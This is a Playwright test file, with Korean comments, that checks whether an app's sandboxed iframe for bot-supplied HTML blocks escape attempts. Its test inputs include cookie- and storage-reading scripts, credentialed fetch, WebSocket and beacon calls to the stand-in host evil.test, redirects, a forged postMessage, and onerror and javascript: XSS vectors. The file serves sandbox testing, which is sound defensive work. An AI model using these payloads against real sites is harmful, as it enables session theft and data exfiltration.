import { expect, test, type Page } from '@playwright/test'

// 나쁜 코드가 든 그림이 Pitter와 바깥에 닿지 못하는지 본다. evil.test로 가는 요청은 여기서 받아 세고 내보내지 않는다.
type Visual = { html: string; isolated?: boolean; links?: string[] }

async function open(page: Page, visual: Visual) {
  const out: string[] = []
  const popups: string[] = []
  page.context().on('page', (p) => popups.push(p.url()))
  await page.context().route(/evil\.test|cdn\.jsdelivr\.net/, (r) => {
    out.push(r.request().url())
    return r.fulfill({ contentType: 'text/html', body: '<h1>ESCAPED</h1>' })
  })
  page.on('websocket', (w) => {
    if (w.url().includes('evil.test')) out.push(w.url())
  })
  page.on('request', (r) => {
    if (new URL(r.url()).pathname.startsWith('/api/')) out.push(r.url())
  })
  await page.addInitScript((v) => {
    document.cookie = 'krill_secret=1'
    Object.assign(window, { pitterMockVisual: { ok: true, isolated: false, links: [], ...v } })
  }, visual)
  await page.goto('/?mock=1&lang=ko&chat=attack')
  await page.getByRole('button', { name: 'Bots', exact: true }).click()
  await page.locator('[data-member="m1"] button').first().click()
  await expect(page.locator('iframe')).toBeVisible()
  const home = page.url()
  await page.waitForTimeout(1500)
  const frame = page.frames().find((f) => f !== page.mainFrame())!
  return { out, popups, home, frame }
}

test('krill의 쿠키·저장소·화면을 읽지 못한다', async ({ page }) => {
  const { frame } = await open(page, {
    html: `<script>window.r={};
      for (const [k, f] of Object.entries({
        cookie: () => document.cookie, storage: () => localStorage.length, parent: () => parent.document.title, top: () => top.location.href,
      })) { try { r[k] = 'READ ' + f() } catch (e) { r[k] = e.name } }</script>`,
  })
  const r = await frame.evaluate(() => (window as unknown as { r: Record<string, string> }).r)
  expect(Object.keys(r).sort()).toEqual(['cookie', 'parent', 'storage', 'top'])
  // WebKit은 격리된 틀의 쿠키를 오류 대신 빈 값으로 준다.
  expect(['SecurityError', 'READ ']).toContain(r.cookie)
  for (const k of ['storage', 'parent', 'top']) expect(r[k]).toBe('SecurityError')
})

test('요청, 폼, 새 창, 안쪽 틀이 모두 막힌다', async ({ page }) => {
  const { out, popups, home } = await open(page, {
    html: `<img src="https://evil.test/img"><form id="f" action="https://evil.test/form"><input name="a" value="1"></form>
      <iframe src="https://evil.test/frame"></iframe><script src="https://evil.test/x.js"></script>
      <link rel="stylesheet" href="https://evil.test/x.css"><script>
      for (const u of ['/api/v1/hosts', '${test.info().project.use.baseURL}/api/v1/hosts', 'https://evil.test/fetch']) { try { fetch(u, { credentials: 'include' }).catch(() => 0) } catch {} }
      try { new WebSocket('wss://evil.test/ws') } catch {}
      try { navigator.sendBeacon('https://evil.test/beacon', 'x') } catch {}
      try { f.submit() } catch {}
      try { Window.prototype.open.call(window, 'https://evil.test/popup') } catch {}</script>`,
  })
  expect(out).toEqual([])
  expect(popups).toEqual([])
  expect(page.url()).toBe(home)
})

for (const [name, html] of Object.entries({
  'location.href': `<script>location.href = 'https://evil.test/nav'</script>`,
  'data: 주소': `<script>location.href = 'data:text/html,<img src=https://evil.test/data>'</script>`,
  'meta refresh': `<meta http-equiv="refresh" content="0;url=https://evil.test/refresh">`,
  '링크 누르기': `<a id="a" href="https://evil.test/link" target="_self">x</a><script>a.click()</script>`,
  '맨 위 화면 이동': `<script>try { top.location.href = 'https://evil.test/top' } catch {}</script>`,
}))
  test(`다른 주소로 가지 못한다: ${name}`, async ({ page }) => {
    const { out, home } = await open(page, { html })
    expect(out).toEqual([])
    expect(page.url()).toBe(home)
    expect(page.frames().filter((f) => /^(data:|https:)/.test(f.url()))).toEqual([])
  })

test('링크 열기 메시지를 꾸며 보내도 열리지 않고, 사람이 누르면 열린다', async ({ page }) => {
  const { popups, frame } = await open(page, {
    html: `<a id="real" href="https://evil.test/real">원본</a><script>
      const channel = /"channel":"([a-f0-9]+)"/.exec(document.documentElement.innerHTML)[1]
      window.sent = channel
      for (let i = 0; i < 3; i++) parent.postMessage({ type: 'orca-visual-open-link', channel, url: 'https://evil.test/forged' }, '*')</script>`,
  })
  // 채널은 실제로 읽힌다. 그래서 사람이 눌렀는지를 따로 본다.
  expect(await frame.evaluate(() => (window as unknown as { sent: string }).sent)).toMatch(/^[a-f0-9]{32}$/)
  expect(popups).toEqual([])
  const opened = page.context().waitForEvent('page')
  await frame.locator('#real').click()
  expect((await opened).url()).toMatch(/evil\.test\/real|about:blank/)
})

test('로컬 이미지가 든 그림은 스크립트도 허용 주소도 쓰지 못한다', async ({ page }) => {
  const { out, frame } = await open(page, {
    isolated: true,
    html: `<p id="p">그대로</p><img src="https://cdn.jsdelivr.net/x.png"><script>p.textContent = '실행됨'</script>
      <img src="x" onerror="p.textContent='실행됨'"><a id="j" href="javascript:p.textContent='실행됨'">x</a>`,
  })
  await frame.locator('#j').click()
  expect(await frame.locator('#p').textContent()).toBe('그대로')
  expect(out).toEqual([])
})
